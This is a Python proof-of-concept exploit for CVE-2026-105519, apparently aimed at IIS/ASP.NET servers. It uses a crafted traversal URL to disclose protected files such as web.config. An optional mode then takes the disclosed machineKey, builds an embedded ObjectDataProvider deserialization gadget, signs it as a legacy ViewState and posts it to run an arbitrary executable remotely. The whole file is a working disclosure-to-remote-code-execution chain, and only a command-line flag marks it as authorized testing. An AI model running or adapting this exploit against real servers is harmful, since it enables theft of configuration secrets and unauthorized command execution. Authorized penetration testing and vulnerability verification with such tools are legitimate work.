#!/usr/bin/env python3
"""CVE-2026-105519 source-disclosure and optional machineKey-to-ViewState PoC.

Authorized testing only. The default mode proves protected-source disclosure.
--rce additionally uses a disclosed static machineKey to submit a legacy ViewState
payload; command execution must be confirmed by its side effect, not by HTTP status.
"""
import argparse
import base64
import hashlib
import hmac
import http.client
import re
import ssl
import sys
import uuid
import xml.etree.ElementTree as ET
from html.parser import HTMLParser
from urllib.parse import urlencode, urlsplit
from xml.sax.saxutils import escape


TEMPLATE_B64 = (
    '/wEykgcAAQAAAP////8BAAAAAAAAAAwCAAAAXk1pY3Jvc29mdC5Qb3dlclNoZWxsLkVkaXRvciwgVmVyc2lvbj0zLjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPTMxYmYzODU2YWQzNjRlMzUFAQAAAEJNaWNyb3NvZnQuVmlzdWFsU3R1ZGlvLlRleHQuRm9ybWF0dGluZy5UZXh0Rm9ybWF0dGluZ1J1blByb3BlcnRpZXMBAAAAD0ZvcmVncm91bmRCcnVzaAECAAAABgMAAAC0BTxPYmplY3REYXRhUHJvdmlkZXIgSXNJbml0aWFsTG9hZEVuYWJsZWQ9IkZhbHNlIiBNZXRob2ROYW1lPSJTdGFydCIgeG1sbnM9Imh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd2luZngvMjAwNi94YW1sL3ByZXNlbnRhdGlvbiIgeG1sbnM6c2Q9ImNsci1uYW1lc3BhY2U6U3lzdGVtLkRpYWdub3N0aWNzO2Fzc2VtYmx5PVN5c3RlbSIgeG1sbnM6eD0iaHR0cDovL3NjaGVtYXMubWljcm9zb2Z0LmNvbS93aW5meC8yMDA2L3hhbWwiPg0KICA8T2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KICAgIDxzZDpQcm9jZXNzPg0KICAgICAgPHNkOlByb2Nlc3MuU3RhcnRJbmZvPg0KICAgICAgICA8c2Q6UHJvY2Vzc1N0YXJ0SW5mbyBQYXNzd29yZD0ie3g6TnVsbH0iIFN0YW5kYXJkRXJyb3JFbmNvZGluZz0ie3g6TnVsbH0iIFN0YW5kYXJkT3V0cHV0RW5jb2Rpbmc9Int4Ok51bGx9IiBBcmd1bWVudHM9IkFSR1NQTEFDRUhPTERFUkFSR1NQTEFDRUhPTERFUiIgRG9tYWluPSIiIEZpbGVOYW1lPSJDOlxGSUxFUExBQ0VIT0xERVIuZXhlIiBMb2FkVXNlclByb2ZpbGU9IkZhbHNlIiBVc2VyTmFtZT0iIiAvPg0KICAgICAgPC9zZDpQcm9jZXNzLlN0YXJ0SW5mbz4NCiAgICA8L3NkOlByb2Nlc3M+DQogIDwvT2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KPC9PYmplY3REYXRhUHJvdmlkZXI+Cw=='
)
PLACEHOLDERS = (b'ARGSPLACEHOLDERARGSPLACEHOLDER', rb'C:\FILEPLACEHOLDER.exe')
XAML_START = b'<ObjectDataProvider '
XAML_END = b'</ObjectDataProvider>'


def read7(data, offset):
    """Read a 7-bit encoded integer; return (value, next offset)."""
    value = shift = 0
    while True:
        byte = data[offset]
        offset += 1
        value |= (byte & 0x7F) << shift
        shift += 7
        if not byte & 0x80:
            return value, offset


def write7(number):
    out = bytearray()
    while True:
        byte = number & 0x7F
        number >>= 7
        if number:
            out.append(byte | 0x80)
        else:
            out.append(byte)
            return bytes(out)


def prefixed_xaml(data):
    """Locate the length-prefixed XAML string in the TextFormattingRunProperties graph."""
    start = data.index(XAML_START)
    end = data.index(XAML_END, start) + len(XAML_END)
    for width in range(1, 6):
        if start < width:
            continue
        try:
            length, offset = read7(data, start - width)
        except IndexError:
            continue
        if offset == start and length == end - start:
            return start - width, start, end
    raise ValueError('XAML length prefix not found')


def build(executable, arguments):
    """Return base64 LosFormatter data for Process.Start(executable, arguments)."""
    data = base64.b64decode(TEMPLATE_B64)
    length, offset = read7(data, 3)
    if offset + length != len(data):
        raise ValueError('template stream length mismatch')
    stream = data[offset:]
    values = (escape(arguments, {'"': '&quot;'}).encode('utf-8'),
              escape(executable, {'"': '&quot;'}).encode('utf-8'))
    for old, new in zip(PLACEHOLDERS, values):
        prefix_start, start, end = prefixed_xaml(stream)
        xaml = stream[start:end]
        if xaml.count(old) != 1:
            raise ValueError('template placeholder not unique')
        replacement = xaml.replace(old, new)
        stream = stream[:prefix_start] + write7(len(replacement)) + replacement + stream[end:]
    return base64.b64encode(b'\xff\x01\x32' + write7(len(stream)) + stream).decode('ascii')


def selftest():
    if build(r'C:\FILEPLACEHOLDER.exe', 'ARGSPLACEHOLDERARGSPLACEHOLDER') != TEMPLATE_B64:
        raise AssertionError('template round trip failed')
    long_arguments = 'A' * 5000
    payload = base64.b64decode(build(r'C:\Windows\System32\cmd.exe', long_arguments))
    prefixed_xaml(payload)
    length, offset = read7(payload, 3)
    if offset + length != len(payload):
        raise AssertionError('outer stream length encoding failed')
    if long_arguments.encode() not in payload:
        raise AssertionError('long argument encoding failed')
    special_arguments = 'a&b <c> "d"'
    special_payload = base64.b64decode(build(r'C:\Windows\System32\cmd.exe', special_arguments))
    _, special_start, special_end = prefixed_xaml(special_payload)
    special_xaml = special_payload[special_start:special_end].decode('utf-8')
    if 'a&amp;b &lt;c&gt; &quot;d&quot;' not in special_xaml or 'a&b <c>' in special_xaml:
        raise AssertionError('XML metacharacter escaping failed')
    print('selftest ok: template round trip, XML escaping, 5000-byte argument')


def legacy_mac(data, validation_key, generator):
    """Return the legacy ASP.NET HMAC-SHA1 MAC using the page generator."""
    key = bytes.fromhex(validation_key)
    page_hash = int(generator, 16).to_bytes(4, 'little')
    return hmac.new(key, data + page_hash, hashlib.sha1).digest()


def sign_legacy(data, validation_key, generator):
    """Return base64 data with the legacy MAC appended."""
    return base64.b64encode(data + legacy_mac(data, validation_key, generator)).decode('ascii')


class HiddenFields(HTMLParser):
    def __init__(self):
        super().__init__()
        self.fields = {}

    def handle_starttag(self, tag, attrs):
        attributes = dict(attrs)
        if tag.lower() == 'input' and attributes.get('type', '').lower() == 'hidden':
            if attributes.get('name'):
                self.fields[attributes['name']] = attributes.get('value', '')


def request(base, path, timeout, insecure, method='GET', form=None):
    parts = urlsplit(base)
    if parts.scheme not in ('http', 'https') or not parts.hostname or parts.username or parts.password:
        raise ValueError('target must be an http(s) URL without credentials')
    if parts.path not in ('', '/'):
        raise ValueError('put the base URL only in --target; use --file for the resource path')
    if parts.scheme == 'https':
        context = ssl.create_default_context()
        if insecure:
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        connection = http.client.HTTPSConnection(parts.hostname, parts.port, timeout=timeout, context=context)
    else:
        connection = http.client.HTTPConnection(parts.hostname, parts.port, timeout=timeout)
    headers = {
        'User-Agent': 'cve-2026-105519-poc/1.1',
        'Accept': '*/*',
        'Connection': 'close',
    }
    body = None
    if form is not None:
        body = urlencode(form).encode('ascii')
        headers['Content-Type'] = 'application/x-www-form-urlencoded'
    try:
        connection.request(method, path, body=body, headers=headers)
        response = connection.getresponse()
        content = response.read()
        return {
            'status': response.status,
            'location': response.getheader('Location'),
            'body': content,
            'body_sha256': hashlib.sha256(content).hexdigest(),
        }
    finally:
        connection.close()


def attack_path(file_name, nonce):
    return f'/(X(A))/{file_name}.js/ssssss/..?\\..\\\\\\?rid={nonce}'


def validate_common(parser, args):
    if args.sha256 and not re.fullmatch(r'[0-9a-fA-F]{64}', args.sha256):
        parser.error('--sha256 must contain exactly 64 hexadecimal characters')
    if not re.fullmatch(r'[A-Za-z0-9_./-]+', args.file) or '..' in args.file.split('/'):
        parser.error('--file must contain only URL-safe path segments and no ..')
    if args.rce:
        if not args.viewstate_page or not args.exe:
            parser.error('--rce requires --viewstate-page and --exe')
        if not re.fullmatch(r'/[A-Za-z0-9_./-]+', args.viewstate_page) or '..' in args.viewstate_page.split('/'):
            parser.error('--viewstate-page must be an absolute URL-safe path without a query')


def disclosure(args):
    nonce = uuid.uuid4().hex
    direct_path = f'/{args.file}?rid={nonce}'
    crafted_path = attack_path(args.file, nonce)
    expected = args.sha256.lower()
    try:
        direct = request(args.target, direct_path, args.timeout, args.insecure)
        if direct['body_sha256'] == expected:
            print('CONTROL-FAILED: direct anonymous access already returns the protected content')
            return 2
        attack = request(args.target, crafted_path, args.timeout, args.insecure)
    except (OSError, ValueError, http.client.HTTPException) as error:
        print(f'UNDETERMINED: {type(error).__name__}: {error}')
        return 2
    print('direct_path=' + direct_path)
    print('direct_status=' + str(direct['status']))
    print('direct_location=' + str(direct['location']))
    print('direct_body_sha256=' + direct['body_sha256'])
    print('attack_path=' + crafted_path)
    print('attack_status=' + str(attack['status']))
    print('attack_body_sha256=' + attack['body_sha256'])
    print('expected_sha256=' + expected)
    if attack['body_sha256'] == expected:
        print('VERDICT: VULNERABLE - unauthenticated protected-source disclosure')
        return 0
    if attack['status'] in (400, 401, 403, 404, 410, 440, 500):
        print('VERDICT: NOT-VULNERABLE - patched, blocked, or resource unavailable')
        return 1
    print('VERDICT: UNDETERMINED - response did not match the protected file')
    return 2


def machine_key(body):
    """Return attributes only from the exact active configuration path."""
    if len(body) > 1024 * 1024 or re.search(br'<\s*!\s*(DOCTYPE|ENTITY)', body, re.I):
        return None
    try:
        root = ET.fromstring(body)
    except (ET.ParseError, ValueError, UnicodeError):
        return None
    if root.tag != 'configuration':
        return None
    nodes = root.findall('./system.web/machineKey')
    if len(nodes) != 1:
        return None
    attributes = {name.lower(): value for name, value in nodes[0].attrib.items()}
    return attributes if 'validationkey' in attributes and 'validation' in attributes else None


def rce(args):
    nonce = uuid.uuid4().hex
    direct_path = f'/{args.file}?rid={nonce}'
    crafted_path = attack_path(args.file, nonce)
    try:
        direct = request(args.target, direct_path, args.timeout, args.insecure)
        direct_key = machine_key(direct['body'])
        if direct_key and direct_key.get('validationkey'):
            print('CONTROL-FAILED: direct anonymous access already returns a machineKey')
            return 2
        disclosed = request(args.target, crafted_path, args.timeout, args.insecure)
        print('direct_status=' + str(direct['status']))
        print('direct_body_sha256=' + str(direct['body_sha256']))
        print('attack_path=' + crafted_path)
        print('attack_status=' + str(disclosed['status']))
        print('attack_body_sha256=' + disclosed['body_sha256'])
        key = machine_key(disclosed['body'])
        validation_key = (key or {}).get('validationkey', '')
        if not validation_key or validation_key.lower() == 'autogenerate' or validation_key.lower().endswith(',isolateapps'):
            print('VERDICT: NOT-REPRODUCED - no literal static validationKey with explicit validation was disclosed')
            return 1
        algorithm = key['validation'].upper()
        if algorithm != 'SHA1':
            print(f'UNDETERMINED: validation algorithm {algorithm} is not supported by this legacy payload')
            return 2
        try:
            bytes.fromhex(validation_key)
        except ValueError:
            print('UNDETERMINED: disclosed validationKey is not hexadecimal')
            return 2
        if args.sha256 and disclosed['body_sha256'] != args.sha256.lower():
            print('UNDETERMINED: disclosed configuration does not match --sha256')
            return 2
        attribution = 'verified' if args.sha256 else 'unverified'
        page = request(args.target, args.viewstate_page, args.timeout, args.insecure)
        parser = HiddenFields()
        parser.feed(page['body'].decode('utf-8', 'replace'))
        generator = parser.fields.get('__VIEWSTATEGENERATOR', '')
        if page['status'] != 200 or not re.fullmatch(r'[0-9A-Fa-f]{8}', generator):
            print('UNDETERMINED: the ViewState page did not provide a legacy __VIEWSTATEGENERATOR')
            return 2
        try:
            captured = base64.b64decode(parser.fields.get('__VIEWSTATE', ''), validate=True)
        except ValueError:
            captured = b''
        if len(captured) <= 20 or not hmac.compare_digest(captured[-20:], legacy_mac(captured[:-20], validation_key, generator)):
            print('UNDETERMINED: captured ViewState failed the legacy SHA1 MAC preflight')
            return 2
        print('legacy_preflight=passed')
        signed = sign_legacy(base64.b64decode(build(args.exe, args.args)), validation_key, generator)
        form = {'__VIEWSTATE': signed, '__VIEWSTATEGENERATOR': generator}
        if '__EVENTVALIDATION' in parser.fields:
            form['__EVENTVALIDATION'] = parser.fields['__EVENTVALIDATION']
        response = request(args.target, args.viewstate_page, args.timeout, args.insecure, 'POST', form)
    except (OSError, ValueError, http.client.HTTPException) as error:
        print(f'UNDETERMINED: {type(error).__name__}: {error}')
        return 2
    text = response['body'].decode('utf-8', 'replace')
    print('viewstate_generator=' + generator)
    print('chain_attribution=' + attribution)
    print('rce_post_status=' + str(response['status']))
    print('rce_response_sha256=' + response['body_sha256'])
    lowered = text.lower()
    if 'validation of viewstate mac failed' in lowered or 'failed integrity check' in lowered:
        print('VERDICT: RCE-NOT-REPRODUCED - ViewState MAC rejected')
        return 1
    gadget_reached = 'objectdataprovider' in lowered and 'textformattingrunproperties' in lowered
    if response['status'] in (301, 302, 303, 307, 308, 400, 401, 403, 404, 410, 440) and not gadget_reached:
        print('VERDICT: UNDETERMINED - ViewState endpoint refused or redirected the request')
        return 2
    prefix = 'CVE-2026-105519-RCE-CHAIN' if args.sha256 else 'KNOWN-KEY-VIEWSTATE'
    if gadget_reached:
        print(f'VERDICT: {prefix}-PAYLOAD-REACHED-OBJECTDATAPROVIDER - confirm Process.Start by its side effect')
    else:
        print(f'VERDICT: {prefix}-PAYLOAD-DELIVERED - execution is unconfirmed; verify the command side effect')
    return 3


def main():
    parser = argparse.ArgumentParser(description='CVE-2026-105519 disclosure and optional ViewState RCE PoC')
    parser.add_argument('--i-have-authorization', action='store_true')
    parser.add_argument('target', nargs='?', help='base URL, for example https://iis.example')
    parser.add_argument('--file', default='web.config', help='resource path without a leading slash')
    parser.add_argument('--sha256', help='expected SHA-256 of the complete protected file')
    parser.add_argument('--rce', action='store_true', help='use a disclosed static machineKey for ViewState RCE')
    parser.add_argument('--viewstate-page', help='anonymous legacy WebForms page, for example /viewstate.aspx')
    parser.add_argument('--exe', help='executable for --rce')
    parser.add_argument('--args', default='', help='argument string for --rce')
    parser.add_argument('--selftest', action='store_true', help='check the offline payload builder')
    parser.add_argument('--timeout', type=float, default=15)
    parser.add_argument('--insecure', action='store_true', help='disable TLS certificate verification')
    args = parser.parse_args()
    if args.selftest:
        selftest()
        return 0
    if not args.target:
        parser.error('target is required unless --selftest is used')
    if not args.i_have_authorization:
        parser.error('--i-have-authorization is required for network testing')
    validate_common(parser, args)
    if not args.rce and not args.sha256:
        parser.error('--sha256 is required for disclosure mode')
    return rce(args) if args.rce else disclosure(args)


if __name__ == '__main__':
    sys.exit(main())
